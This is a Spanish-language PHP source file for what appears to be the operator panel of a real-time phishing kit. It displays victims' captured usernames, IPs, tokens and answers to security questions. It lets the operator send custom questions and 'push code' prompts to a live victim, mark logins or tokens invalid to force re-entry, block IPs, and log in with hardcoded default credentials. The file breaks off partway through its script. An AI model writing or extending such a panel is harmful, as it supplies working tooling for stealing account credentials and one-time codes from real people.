<?php
session_start();

$usuario_admin = getenv('ADMIN_USER') ?: "admi";
$clave_admin   = getenv('ADMIN_PASS') ?: "lidersupremo";

$timeout = 7200;
if (isset($_SESSION['autenticado']) && isset($_SESSION['ultimo_acceso'])) {
    if (time() - $_SESSION['ultimo_acceso'] > $timeout) {
        unset($_SESSION['autenticado']);
        unset($_SESSION['ultimo_acceso']);
    }
}
if (isset($_SESSION['autenticado'])) {
    $_SESSION['ultimo_acceso'] = time();
}

$ruta_datos         = "/tmp/datos.txt";
$ruta_estado_token  = "/tmp/estado_token.txt";
$ruta_estado_login  = "/tmp/estado_login.txt";
$archivo_bloqueados = "/tmp/ips_bloqueadas.txt";
$ruta_pregunta1     = "/tmp/pregunta1.txt";
$ruta_pregunta2     = "/tmp/pregunta2.txt";
$ruta_respuesta1    = "/tmp/respuesta1.txt";
$ruta_respuesta2    = "/tmp/respuesta2.txt";
$ruta_actividad     = "/tmp/actividad.txt";
$ruta_tiempos       = "/tmp/token_tiempo.txt";
$ruta_push          = "/tmp/signal_push.txt";

foreach ([$ruta_datos, $ruta_estado_token, $ruta_estado_login, $archivo_bloqueados, $ruta_pregunta1, $ruta_pregunta2, $ruta_respuesta1, $ruta_respuesta2, $ruta_actividad, $ruta_tiempos, $ruta_push] as $ruta) {
    if (!file_exists($ruta)) { @file_put_contents($ruta, ""); }
}

$ips_bloqueadas = [];
if (file_exists($archivo_bloqueados)) {
    $ips_bloqueadas = file($archivo_bloqueados, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
}

if (isset($_GET['accion']) && isset($_SESSION['autenticado'])) {
    $accion = $_GET['accion'];
    if ($accion === 'token_invalido') { @file_put_contents($ruta_estado_token, "invalido"); } 
    elseif ($accion === 'login_invalido') { @file_put_contents($ruta_estado_login, "invalido"); } 
    elseif ($accion === 'borrar_todo') {
        @file_put_contents($ruta_datos, "");
        @file_put_contents($ruta_estado_token, "");
        @file_put_contents($ruta_estado_login, "");
        @file_put_contents($ruta_pregunta1, "");
        @file_put_contents($ruta_pregunta2, "");
        @file_put_contents($ruta_respuesta1, "");
        @file_put_contents($ruta_respuesta2, "");
        @file_put_contents($ruta_actividad, "");
        @file_put_contents($ruta_tiempos, "");
        @file_put_contents($ruta_push, "");
    } 
    elseif ($accion === 'bloquear_ip' && isset($_GET['ip'])) {
        $ip_a_bloquear = trim($_GET['ip']);
        if (!in_array($ip_a_bloquear, $ips_bloqueadas)) {
            $ips_bloqueadas[] = $ip_a_bloquear;
            @file_put_contents($archivo_bloqueados, implode(PHP_EOL, $ips_bloqueadas) . PHP_EOL, LOCK_EX);
        }
    } 
    elseif ($accion === 'desbloquear_ip' && isset($_GET['ip'])) {
        $ip_a_liberar = trim($_GET['ip']);
        $ips_bloqueadas = array_filter($ips_bloqueadas, function($i) use ($ip_a_liberar) { return trim($i) !== $ip_a_liberar; });
        @file_put_contents($archivo_bloqueados, implode(PHP_EOL, $ips_bloqueadas) . PHP_EOL, LOCK_EX);
    }
    header("Location: panel.php");
    exit();
}

if (isset($_POST['login_user'])) {
    if ($_POST['login_user'] === $usuario_admin && $_POST['login_pass'] === $clave_admin) {
        $_SESSION['autenticado'] = true;
        $_SESSION['ultimo_acceso'] = time();
        $_SESSION['reproducir_audio_admin'] = true; 
    } else {
        $error = "ACCESO DENEGADO";
    }
}

if (isset($_GET['logout'])) {
    unset($_SESSION['autenticado']);
    unset($_SESSION['ultimo_acceso']);
    header("Location: panel.php");
    exit();
}

function parsearRespuestas($ruta) {
    $porUsuario = [];
    if (!file_exists($ruta)) return $porUsuario;
    $contenido = @file_get_contents($ruta);
    if (!$contenido) return $porUsuario;
    
    $lineas = explode("\n", $contenido);
    foreach ($lineas as $linea) {
        $linea = trim($linea);
        if ($linea === '') continue;
        $partes = explode(" | ", $linea, 3);
        if (count($partes) === 3) {
            $usuario = trim($partes[1]);
            $texto = trim($partes[2]);
            $porUsuario[$usuario] = $texto;
        }
    }
    return $porUsuario;
}

// --- ENDPOINT AJAX PARA DATOS ---
if (isset($_GET['ajax_datos']) && isset($_SESSION['autenticado'])) {
    header('Content-Type: application/json; charset=utf-8');
    header('Cache-Control: no-cache, no-store, must-revalidate, max-age=0');
    header('Pragma: no-cache');
    header('Expires: 0');
    
    $lineas = [];
    if (file_exists($ruta_datos)) {
        $lineas = (array)@file($ruta_datos, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
    }
    
    $respuestas1_map = parsearRespuestas($ruta_respuesta1);
    $respuestas2_map = parsearRespuestas($ruta_respuesta2);
    
    $actividad = [];
    if (file_exists($ruta_actividad)) {
        $lineas_act = file($ruta_actividad, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        foreach ($lineas_act as $linea) {
            $partes = explode("|", $linea);
            if (count($partes) === 2) {
                $u = trim($partes[0]);
                $t = intval($partes[1]);
                if (!isset($actividad[$u]) || $t > $actividad[$u]) {
                    $actividad[$u] = $t;
                }
            }
        }
    }
    
    // Leer timestamps de tokens
    $tiempos_token = [];
    if (file_exists($ruta_tiempos)) {
        $lineas_t = file($ruta_tiempos, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        foreach ($lineas_t as $linea) {
            $partes = explode("|", $linea);
            if (count($partes) === 2) {
                $u = trim($partes[0]);
                $t = intval($partes[1]);
                if (!isset($tiempos_token[$u]) || $t > $tiempos_token[$u]) {
                    $tiempos_token[$u] = $t;
                }
            }
        }
    }
    
    $p1_global = file_exists($ruta_pregunta1) ? trim(@file_get_contents($ruta_pregunta1)) : '';
    $p2_global = file_exists($ruta_pregunta2) ? trim(@file_get_contents($ruta_pregunta2)) : '';
    
    echo json_encode([
        'total' => count($lineas),
        'lineas' => array_values($lineas),
        'bloqueados' => array_values($ips_bloqueadas),
        'respuestas1_map' => $respuestas1_map,
        'respuestas2_map' => $respuestas2_map,
        'actividad' => $actividad,
        'tiempos_token' => $tiempos_token,
        'pregunta1_global' => $p1_global,
        'pregunta2_global' => $p2_global,
        'timestamp_servidor' => time()
    ]);
    exit();
}

if (isset($_GET['ajax_pregunta']) && isset($_SESSION['autenticado'])) {
    $num = isset($_GET['num']) ? intval($_GET['num']) : 0;
    $texto = isset($_GET['texto']) ? trim($_GET['texto']) : '';
    header('Content-Type: text/plain');
    
    if ($num === 1) {
        @file_put_contents($ruta_pregunta1, $texto, LOCK_EX);
        echo 'OK';
    } elseif ($num === 2) {
        @file_put_contents($ruta_pregunta2, $texto, LOCK_EX);
        echo 'OK';
    } else {
        echo 'ERROR';
    }
    exit();
}

if (isset($_GET['ajax_limpiar_respuestas']) && isset($_SESSION['autenticado'])) {
    @file_put_contents($ruta_respuesta1, "");
    @file_put_contents($ruta_respuesta2, "");
    header('Content-Type: text/plain');
    echo 'OK';
    exit();
}

// --- ENDPOINT AJAX PARA ENVIAR PUSH AL CLIENTE ---
if (isset($_GET['ajax_push']) && isset($_SESSION['autenticado'])) {
    $usuario_push = isset($_GET['u']) ? trim($_GET['u']) : '';
    header('Content-Type: text/plain');
    
    if ($usuario_push === '') {
        echo 'ERROR';
        exit();
    }
    
    $registro = $usuario_push . "|" . time() . PHP_EOL;
    @file_put_contents($ruta_push, $registro, FILE_APPEND | LOCK_EX);
    
    if (file_exists($ruta_push) && filesize($ruta_push) > 50000) {
        @file_put_contents($ruta_push, "");
    }
    
    echo 'OK';
    exit();
}

if (!isset($_SESSION['autenticado'])):
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<title>ACCESO RESTRINGIDO - SISTEMA 3100</title>
<link href="https://fonts.googleapis.com/css2?family=Orbitron:wght@400;700;900&family=Share+Tech+Mono&display=swap" rel="stylesheet">
<style>
    * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Share Tech Mono', 'Courier New', monospace; }
    
    body { 
        background-color: #050000;
        background-image: url('assets/img/dragon.jpeg');
        background-size: cover;
        background-position: center;
        background-attachment: fixed;
        background-repeat: no-repeat;
        display: flex;
        justify-content: center;
        align-items: center;
        height: 100vh;
        position: relative;
        overflow: hidden;
    }
    
    body::before {
        content: '';
        position: absolute;
        inset: 0;
        background: rgba(5, 0, 0, 0.35);
        z-index: 1;
    }
    
    body::after {
        content: '';
        position: absolute;
        inset: 0;
        background: repeating-linear-gradient(0deg, transparent, transparent 2px, rgba(255, 0, 51, 0.05) 2px, rgba(255, 0, 51, 0.05) 4px);
        z-index: 2;
        pointer-events: none;
    }
    
    .login-box {
        position: relative;
        z-index: 10;
        background: rgba(10, 0, 5, 0.75);
        padding: 50px 40px;
        border-radius: 4px;
        width: 400px;
        text-align: center;
        border: 1px solid rgba(255, 0, 51, 0.7);
        box-shadow: 0 0 40px rgba(255, 0, 51, 0.6), inset 0 0 40px rgba(255, 0, 51, 0.1);
        backdrop-filter: blur(6px);
        clip-path: polygon(0 15px, 15px 0, calc(100% - 15px) 0, 100% 15px, 100% calc(100% - 15px), calc(100% - 15px) 100%, 15px 100%, 0 calc(100% - 15px));
    }
    
    .login-box::before {
        content: '◢ SYSTEM ACCESS ◣';
        position: absolute;
        top: -12px;
        left: 50%;
        transform: translateX(-50%);
        background: #050000;
        color: #ff0033;
        font-family: 'Orbitron', sans-serif;
        font-size: 11px;
        font-weight: 700;
        letter-spacing: 3px;
        padding: 0 12px;
        text-shadow: 0 0 10px #ff0033;
    }
    
    .login-box h3 { 
        color: #ff0033;
        margin-bottom: 30px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 900;
        font-size: 20px;
        letter-spacing: 4px;
        text-shadow: 0 0 15px rgba(255, 0, 51, 0.9), 0 0 30px rgba(255, 0, 51, 0.5);
    }
    
    .login-box input { 
        width: 100%;
        padding: 15px;
        margin: 12px 0;
        background: rgba(255, 0, 51, 0.05);
        border: 1px solid rgba(255, 0, 51, 0.5);
        border-radius: 2px;
        color: #ffcccc;
        font-size: 14px;
        outline: none;
        font-family: 'Share Tech Mono', monospace;
        letter-spacing: 1px;
        transition: all 0.3s;
    }
    
    .login-box input::placeholder { color: #663333; letter-spacing: 2px; }
    
    .login-box input:focus {
        border-color: #ff0033;
        box-shadow: 0 0 20px rgba(255, 0, 51, 0.7), inset 0 0 20px rgba(255, 0, 51, 0.15);
        background: rgba(255, 0, 51, 0.1);
    }
    
    .login-box button { 
        width: 100%;
        padding: 15px;
        margin-top: 15px;
        background: linear-gradient(135deg, #ff0033, #cc0022);
        color: #fff;
        border: none;
        border-radius: 2px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 700;
        cursor: pointer;
        font-size: 14px;
        letter-spacing: 4px;
        transition: all 0.3s;
        box-shadow: 0 0 20px rgba(255, 0, 51, 0.8);
        clip-path: polygon(8px 0, 100% 0, 100% calc(100% - 8px), calc(100% - 8px) 100%, 0 100%, 0 8px);
    }
    
    .login-box button:hover { 
        background: linear-gradient(135deg, #ff1a4d, #ff0033);
        box-shadow: 0 0 40px rgba(255, 0, 51, 1);
        transform: translateY(-2px);
    }
    
    .error { 
        color: #ff3366;
        font-size: 12px;
        margin-bottom: 15px;
        font-family: 'Orbitron', sans-serif;
        letter-spacing: 2px;
        animation: blink 1s infinite;
    }
    
    @keyframes blink {
        0%, 100% { opacity: 1; }
        50% { opacity: 0.3; }
    }
</style>
</head>
<body>
    <div class="login-box">
        <h3>ACCESS DENIED</h3>
        <?php if(isset($error)) echo "<p class='error'>⚠ $error ⚠</p>"; ?>
        <form method="POST">
            <input type="text" name="login_user" placeholder="USER_ID" required>
            <input type="password" name="login_pass" placeholder="ACCESS_KEY" required>
            <button type="submit">AUTHENTICATE</button>
        </form>
    </div>
</body>
</html>
<?php exit(); endif; ?>

<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<title>NEURAL COMMAND CENTER - 3100</title>
<link href="https://fonts.googleapis.com/css2?family=Orbitron:wght@400;700;900&family=Share+Tech+Mono&display=swap" rel="stylesheet">
<style>
    :root {
        --neon-red: #ff0033;
        --neon-red-dark: #cc0022;
        --neon-green: #00ff88;
        --neon-yellow: #ffcc00;
        --panel-bg: rgba(15, 0, 5, 0.7);
        --panel-border: rgba(255, 0, 51, 0.5);
        --text-primary: #ffcccc;
        --text-secondary: #ff6666;
        --text-dim: #aa4444;
    }
    
    * { box-sizing: border-box; font-family: 'Share Tech Mono', 'Courier New', monospace; }
    
    body {
        margin: 0;
        padding: 15px;
        min-height: 100vh;
        background-color: #050000;
        background-image: url('assets/img/dragon.jpeg');
        background-size: cover;
        background-position: center;
        background-attachment: fixed;
        background-repeat: no-repeat;
        position: relative;
        color: var(--text-primary);
    }
    
    body::before {
        content: '';
        position: fixed;
        inset: 0;
        background: rgba(5, 0, 0, 0.4);
        pointer-events: none;
        z-index: 0;
    }
    
    body::after {
        content: '';
        position: fixed;
        inset: 0;
        background: repeating-linear-gradient(0deg, transparent, transparent 2px, rgba(255, 0, 51, 0.04) 2px, rgba(255, 0, 51, 0.04) 4px);
        pointer-events: none;
        z-index: 1;
    }
    
    .header { 
        position: relative;
        z-index: 2;
        display: flex;
        justify-content: space-between;
        align-items: center;
        background: var(--panel-bg);
        padding: 12px 20px;
        border-radius: 2px;
        border: 1px solid var(--panel-border);
        box-shadow: 0 0 25px rgba(255, 0, 51, 0.4);
        flex-wrap: wrap;
        gap: 10px;
        backdrop-filter: blur(6px);
        clip-path: polygon(0 10px, 10px 0, calc(100% - 10px) 0, 100% 10px, 100% calc(100% - 10px), calc(100% - 10px) 100%, 10px 100%, 0 calc(100% - 10px));
    }
    
    .header h2 { 
        font-family: 'Orbitron', sans-serif;
        font-size: 16px;
        margin: 0;
        color: var(--neon-red);
        font-weight: 900;
        letter-spacing: 4px;
        text-shadow: 0 0 10px var(--neon-red);
    }
    
    .preguntas-panel {
        position: relative;
        z-index: 2;
        margin-top: 12px;
        background: var(--panel-bg);
        border-radius: 2px;
        border: 1px solid var(--panel-border);
        box-shadow: 0 0 20px rgba(255, 0, 51, 0.35);
        backdrop-filter: blur(6px);
        padding: 10px 14px;
        display: grid;
        grid-template-columns: 1fr 1fr;
        gap: 10px;
    }
    
    .pregunta-row {
        display: flex;
        align-items: center;
        gap: 8px;
    }
    
    .pregunta-row .label {
        font-family: 'Orbitron', sans-serif;
        font-size: 10px;
        font-weight: 700;
        color: var(--neon-red);
        letter-spacing: 1px;
        white-space: nowrap;
    }
    
    .pregunta-row input {
        flex: 1;
        padding: 6px 10px;
        background: rgba(255, 0, 51, 0.08);
        border: 1px solid rgba(255, 0, 51, 0.4);
        border-radius: 2px;
        color: #ffcccc;
        font-family: 'Share Tech Mono', monospace;
        font-size: 11px;
        outline: none;
        min-width: 0;
    }
    
    .pregunta-row input:focus {
        border-color: var(--neon-red);
        box-shadow: 0 0 10px rgba(255, 0, 51, 0.5);
    }
    
    .btn-enviar, .btn-limpiar {
        padding: 6px 10px;
        border-radius: 2px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 700;
        font-size: 10px;
        letter-spacing: 1px;
        cursor: pointer;
        white-space: nowrap;
    }
    
    .btn-enviar {
        background: linear-gradient(135deg, #ff0033, #990022);
        color: #fff;
        border: 1px solid #ff0033;
        box-shadow: 0 0 10px rgba(255, 0, 51, 0.6);
    }
    .btn-enviar:hover { box-shadow: 0 0 20px rgba(255, 0, 51, 1); }
    
    .btn-limpiar {
        background: rgba(255, 0, 51, 0.15);
        color: var(--neon-red);
        border: 1px solid var(--neon-red);
    }
    .btn-limpiar:hover { background: var(--neon-red); color: #fff; }
    
    .mensaje-estado {
        grid-column: 1 / -1;
        font-size: 10px;
        color: var(--text-dim);
        letter-spacing: 1px;
        min-height: 12px;
    }
    
    .clientes-container {
        position: relative;
        z-index: 2;
        margin-top: 12px;
        display: flex;
        flex-direction: column;
        gap: 8px;
    }
    
    .cliente-card {
        background: var(--panel-bg);
        border-radius: 4px;
        border: 1px solid var(--panel-border);
        box-shadow: 0 0 15px rgba(255, 0, 51, 0.3);
        backdrop-filter: blur(6px);
        padding: 10px 14px;
        display: grid;
        grid-template-columns: 130px 110px 110px 90px 100px 1fr 90px 160px;
        align-items: center;
        gap: 12px;
        border-left-width: 4px;
        transition: all 0.3s;
        min-width: 0;
    }
    
    .cliente-card:hover {
        box-shadow: 0 0 25px rgba(255, 0, 51, 0.6);
    }
    
    .campo {
        display: flex;
        flex-direction: column;
        gap: 3px;
        min-width: 0;
    }
    
    .campo-label {
        font-family: 'Orbitron', sans-serif;
        font-size: 8px;
        font-weight: 700;
        color: var(--text-dim);
        letter-spacing: 1.5px;
        text-transform: uppercase;
    }
    
    .campo-valor {
        font-family: 'Share Tech Mono', monospace;
        font-size: 12px;
        color: var(--text-primary);
        word-break: break-word;
        line-height: 1.3;
        overflow: hidden;
        text-overflow: ellipsis;
    }
    
    .valor-ip {
        display: inline-block;
        padding: 3px 8px;
        border-radius: 2px;
        font-weight: 700;
        font-size: 11px;
        letter-spacing: 0.5px;
        white-space: nowrap;
    }
    
    .valor-usuario {
        font-weight: 700;
        font-size: 13px;
        white-space: nowrap;
        overflow: hidden;
        text-overflow: ellipsis;
    }
    
    .valor-token {
        font-weight: 700;
        font-size: 15px;
        letter-spacing: 2px;
        color: var(--neon-red);
        text-shadow: 0 0 8px rgba(255, 0, 51, 0.8);
    }
    
    .timer-container {
        display: flex;
        flex-direction: column;
        align-items: center;
        gap: 2px;
    }
    
    .timer-circle-wrapper {
        position: relative;
        width: 55px;
        height: 55px;
    }
    
    .timer-svg {
        transform: rotate(-90deg);
        width: 100%;
        height: 100%;
    }
    
    .timer-bg-circle {
        fill: none;
        stroke: rgba(255, 0, 51, 0.15);
        stroke-width: 4;
    }
    
    .timer-progress-circle {
        fill: none;
        stroke-width: 4;
        stroke-linecap: round;
        transition: stroke-dashoffset 0.9s linear, stroke 0.3s;
    }
    
    .timer-number {
        position: absolute;
        top: 50%;
        left: 50%;
        transform: translate(-50%, -50%);
        font-family: 'Orbitron', sans-serif;
        font-size: 16px;
        font-weight: 900;
        letter-spacing: -1px;
    }
    
    .timer-unidad {
        font-size: 8px;
        font-weight: 700;
        opacity: 0.7;
    }
    
    .timer-container.corriendo .timer-progress-circle {
        stroke: #ffaa00;
        filter: drop-shadow(0 0 4px #ffaa00);
    }
    .timer-container.corriendo .timer-number {
        color: #ffaa00;
        text-shadow: 0 0 8px rgba(255, 170, 0, 0.8);
    }
    .timer-container.corriendo .timer-unidad { color: #ffaa00; }
    
    .timer-container.listo .timer-progress-circle {
        stroke: var(--neon-green);
        filter: drop-shadow(0 0 6px var(--neon-green));
        animation: pulse-timer-list 1s infinite;
    }
    .timer-container.listo .timer-number {
        color: var(--neon-green);
        text-shadow: 0 0 10px rgba(0, 255, 136, 0.9);
        animation: pulse-timer-list 1s infinite;
    }
    .timer-container.listo .timer-unidad { color: var(--neon-green); }
    
    @keyframes pulse-timer-list {
        0%, 100% { transform: scale(1); }
        50% { transform: scale(1.08); }
    }
    
    .timer-container.vacio .timer-progress-circle {
        stroke: rgba(255, 0, 51, 0.3);
    }
    .timer-container.vacio .timer-number {
        color: var(--text-dim);
        font-size: 10px;
        letter-spacing: 0;
    }
    
    .timer-label {
        font-family: 'Orbitron', sans-serif;
        font-size: 8px;
        font-weight: 700;
        letter-spacing: 1px;
        color: var(--text-dim);
        text-transform: uppercase;
    }
    
    .timer-container.corriendo .timer-label { color: #ffaa00; }
    .timer-container.listo .timer-label { color: var(--neon-green); }
    
    .campo-preguntas {
        display: flex;
        flex-direction: column;
        gap: 4px;
        min-width: 0;
    }
    
    .preg-resp-item {
        display: flex;
        align-items: center;
        gap: 6px;
        padding: 4px 8px;
        background: rgba(0, 255, 136, 0.05);
        border-left: 2px solid var(--neon-green);
        border-radius: 2px;
        font-size: 11px;
        min-width: 0;
    }
    
    .preg-resp-item .pr-preg {
        color: var(--neon-green);
        font-weight: 700;
        font-size: 10px;
        white-space: nowrap;
    }
    
    .preg-resp-item .pr-texto-preg {
        color: #9ca3af;
        font-size: 10px;
        font-style: italic;
        white-space: nowrap;
        overflow: hidden;
        text-overflow: ellipsis;
        max-width: 130px;
    }
    
    .preg-resp-item .pr-arrow {
        color: var(--text-dim);
        font-size: 10px;
    }
    
    .preg-resp-item .pr-resp {
        color: var(--neon-green);
        font-weight: 700;
        font-size: 11px;
        white-space: nowrap;
        overflow: hidden;
        text-overflow: ellipsis;
        text-shadow: 0 0 4px rgba(0, 255, 136, 0.5);
    }
    
    .preg-resp-item.vacio .pr-resp {
        color: var(--text-dim);
        font-style: italic;
        font-weight: 400;
        text-shadow: none;
    }
    
    .estado-cliente {
        display: flex;
        flex-direction: column;
        gap: 3px;
        align-items: center;
    }
    
    .status-indicator {
        display: flex;
        align-items: center;
        gap: 5px;
        padding: 4px 10px;
        border-radius: 12px;
        font-family: 'Orbitron', sans-serif;
        font-size: 9px;
        font-weight: 700;
        letter-spacing: 1px;
        white-space: nowrap;
    }
    
    .status-en-vivo {
        background: rgba(0, 255, 136, 0.15);
        color: var(--neon-green);
        border: 1px solid var(--neon-green);
        box-shadow: 0 0 10px rgba(0, 255, 136, 0.5);
        animation: pulse-green 2s infinite;
    }
    
    @keyframes pulse-green {
        0%, 100% { box-shadow: 0 0 5px rgba(0, 255, 136, 0.4); }
        50% { box-shadow: 0 0 15px rgba(0, 255, 136, 0.8), 0 0 25px rgba(0, 255, 136, 0.4); }
    }
    
    .status-desconectado {
        background: rgba(255, 204, 0, 0.15);
        color: var(--neon-yellow);
        border: 1px solid var(--neon-yellow);
        box-shadow: 0 0 10px rgba(255, 204, 0, 0.4);
    }
    
    .status-dot {
        width: 8px;
        height: 8px;
        border-radius: 50%;
        background: currentColor;
    }
    
    .status-en-vivo .status-dot {
        animation: dot-blink 1s infinite;
    }
    
    @keyframes dot-blink {
        0%, 100% { opacity: 1; }
        50% { opacity: 0.3; }
    }
    
    .acciones {
        display: flex;
        flex-direction: column;
        gap: 4px;
    }
    
    .btn-accion-mini {
        padding: 5px 8px;
        border-radius: 2px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 700;
        font-size: 9px;
        letter-spacing: 1px;
        cursor: pointer;
        text-decoration: none;
        text-align: center;
        transition: all 0.3s;
        border: 1px solid;
        white-space: nowrap;
    }
    
    .btn-cred {
        background: linear-gradient(135deg, #cc0022, #990011);
        color: #fff;
        border-color: #ff0033;
        box-shadow: 0 0 6px rgba(255, 0, 51, 0.4);
    }
    .btn-cred:hover { box-shadow: 0 0 15px rgba(255, 0, 51, 0.9); }
    
    .btn-push {
        background: linear-gradient(135deg, #cc6600, #994d00);
        color: #fff;
        border-color: #ffaa00;
        box-shadow: 0 0 6px rgba(255, 170, 0, 0.4);
    }
    .btn-push:hover { box-shadow: 0 0 15px rgba(255, 170, 0, 0.9); }
    
    .btn-block-ip {
        background: #0a0000;
        color: #ff0033;
        border-color: #ff0033;
        box-shadow: 0 0 6px rgba(255, 0, 51, 0.4);
    }
    .btn-block-ip:hover { background: #ff0033; color: #fff; box-shadow: 0 0 15px rgba(255, 0, 51, 0.9); }
    
    .btn-unblock-ip {
        background: rgba(0, 255, 136, 0.1);
        color: var(--neon-green);
        border-color: var(--neon-green);
    }
    .btn-unblock-ip:hover { background: var(--neon-green); color: #0a1a10; box-shadow: 0 0 15px rgba(0, 255, 136, 0.9); }
    
    .badge-bloqueada {
        background: #cc0000;
        color: #fff;
        padding: 1px 6px;
        border-radius: 2px;
        font-size: 8px;
        margin-left: 4px;
        font-weight: 700;
        font-family: 'Orbitron', sans-serif;
        animation: pulse-red 1.5s infinite;
    }
    
    @keyframes pulse-red {
        0%, 100% { box-shadow: 0 0 5px #cc0000; }
        50% { box-shadow: 0 0 15px #ff0033, 0 0 25px #ff0033; }
    }
    
    .empty-state {
        text-align: center;
        color: var(--text-dim);
        padding: 40px 20px;
        font-size: 12px;
        letter-spacing: 2px;
        background: var(--panel-bg);
        border-radius: 2px;
        border: 1px solid var(--panel-border);
        backdrop-filter: blur(6px);
    }
    
    .btn-borrar { 
        background: linear-gradient(135deg, #ff0033, #990022);
        color: #fff;
        padding: 8px 14px;
        text-decoration: none;
        border-radius: 2px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 700;
        font-size: 10px;
        letter-spacing: 1.5px;
        border: 1px solid var(--neon-red);
        box-shadow: 0 0 12px rgba(255, 0, 51, 0.6);
    }
    .btn-borrar:hover { box-shadow: 0 0 25px rgba(255, 0, 51, 1); }
    
    .logout { 
        background: rgba(255, 0, 51, 0.15);
        color: var(--neon-red);
        padding: 8px 14px;
        text-decoration: none;
        border-radius: 2px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 700;
        font-size: 10px;
        letter-spacing: 1.5px;
        border: 1px solid var(--neon-red);
    }
    .logout:hover { background: var(--neon-red); color: #fff; box-shadow: 0 0 15px rgba(255, 0, 51, 0.9); }
    
    .test-btn { 
        padding: 8px 11px;
        color: #fff;
        border: 1px solid var(--panel-border);
        border-radius: 2px;
        cursor: pointer;
        margin-right: 4px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 700;
        font-size: 10px;
        letter-spacing: 1px;
        background: rgba(255, 0, 51, 0.2);
    }
    .test-btn:hover { box-shadow: 0 0 15px rgba(255, 0, 51, 0.8); }
    
    @media (max-width: 1500px) {
        .cliente-card {
            grid-template-columns: 115px 100px 100px 80px 90px 1fr 80px 140px;
            gap: 8px;
            padding: 8px 10px;
        }
    }
    
    @media (max-width: 1100px) {
        .cliente-card {
            grid-template-columns: 1fr 1fr;
            gap: 8px;
        }
        .campo-preguntas { grid-column: 1 / -1; }
        .acciones { flex-direction: row; flex-wrap: wrap; }
    }
</style>
</head>
<body>

    <div class="header">
        <h2>⬢ NEURAL COMMAND CENTER ⬢</h2>
        <div>
            <button onclick="reproducirAudio('admin')" class="test-btn">TEST ADMIN</button>
            <button onclick="reproducirAudio('login')" class="test-btn">TEST USER</button>
            <button onclick="reproducirAudio('token')" class="test-btn">TEST TOKEN</button>
            <a href="panel.php?accion=borrar_todo" class="btn-borrar" onclick="return confirm('¿Borrar TODOS los registros?');">🗑️ PURGE ALL</a>
            <a href="panel.php?logout=true" class="logout" style="margin-left: 4px;">DISCONNECT</a>
        </div>
    </div>

    <div class="preguntas-panel">
        <div class="pregunta-row">
            <span class="label">⬢ PREGUNTA 1:</span>
            <input type="text" id="pregunta1Admin" placeholder="Primera pregunta..." maxlength="150">
            <button onclick="enviarPregunta(1)" class="btn-enviar">📡 ENVIAR</button>
            <button onclick="limpiarPregunta(1)" class="btn-limpiar">✖</button>
        </div>
        <div class="pregunta-row">
            <span class="label">⬢ PREGUNTA 2:</span>
            <input type="text" id="pregunta2Admin" placeholder="Segunda pregunta..." maxlength="150">
            <button onclick="enviarPregunta(2)" class="btn-enviar">📡 ENVIAR</button>
            <button onclick="limpiarPregunta(2)" class="btn-limpiar">✖</button>
        </div>
        <div class="mensaje-estado" id="mensajeEstado"></div>
    </div>

    <div class="clientes-container" id="clientes-container">
        <div class="empty-state">// INITIALIZING DATA STREAM //</div>
    </div>

    <script>
        let audioActual = null;
        function reproducirAudio(tipo) {
            let archivo = "";
            if (tipo === 'admin') archivo = 'chavez_admin.mp3';
            else if (tipo === 'login') archivo = 'chavez_login.mp3';
            else if (tipo === 'token') archivo = 'chavez_token.mp3';
            if (!archivo) return;
            if (audioActual) { audioActual.pause(); audioActual.currentTime = 0; }
            audioActual = new Audio(archivo);
            audioActual.volume = 1.0;
            audioActual.play().catch(() => {});
        }

        <?php if (isset($_SESSION['reproducir_audio_admin'])): unset($_SESSION['reproducir_audio_admin']); ?>
        window.addEventListener('DOMContentLoaded', () => { reproducirAudio('admin'); });
        <?php endif; ?>

        function enviarPregunta(num) {
            const inputId = num === 1 ? 'pregunta1Admin' : 'pregunta2Admin';
            const input = document.getElementById(inputId);
            const estado = document.getElementById('mensajeEstado');
            const mensaje = input.value.trim();
            
            if (mensaje === '') {
                estado.textContent = '// ERROR: Pregunta ' + num + ' vacía';
                estado.style.color = '#ff3366';
                return;
            }
            
            fetch('panel.php?ajax_pregunta=1&num=' + num + '&texto=' + encodeURIComponent(mensaje), {
                method: 'GET', cache: 'no-store'
            })
            .then(res => res.text())
            .then(data => {
                if (data === 'OK') {
                    estado.textContent = '// ✓ PREGUNTA ' + num + ' ENVIADA';
                    estado.style.color = '#00ff88';
                    input.value = '';
                } else {
                    estado.textContent = '// ERROR AL ENVIAR';
                    estado.style.color = '#ff3366';
                }
            })
            .catch(() => {
                estado.textContent = '// ERROR DE CONEXIÓN';
                estado.style.color = '#ff3366';
            });
        }

        function limpiarPregunta(num) {
            const inputId = num === 1 ? 'pregunta1Admin' : 'pregunta2Admin';
            fetch('panel.php?ajax_pregunta=1&num=' + num + '&texto=', { method: 'GET', cache: 'no-store' })
            .then(res => res.text())
            .then(data => {
                if (data === 'OK') {
                    document.getElementById(inputId).value = '';
                    document.getElementById('mensajeEstado').textContent = '// ✓ PREGUNTA ' + num + ' LIMPIADA';
                }
            });
        }

        // ============================================
        // 🆕 ENVIAR PUSH AL CLIENTE (NUEVO FLUJO)
        // ============================================
        function enviarPush(usuario, tieneToken) {
            let mensaje = tieneToken
                ? '¿PEDIR NUEVO CÓDIGO PUSH?\n\nEl cliente será interrumpido y volverá a la pantalla del push.'
                : '¿ENVIAR EL PUSH AL CLIENTE?\n\nEl cliente será redirigido a la pantalla del código push.';
            
            if (!confirm(mensaje)) return;
            
            fetch('panel.php?ajax_push=1&u=' + encodeURIComponent(usuario), {
                method: 'GET',
                cache: 'no-store'
            })
            .then(res => res.text())
            .then(data => {
                if (data === 'OK') {
                    console.log('Push enviado a:', usuario);
                } else {
                    alert('Error al enviar el push');
                }
            })
            .catch(() => alert('Error de conexión'));
        }

        function colorForIP(ip) {
            let sum = 0;
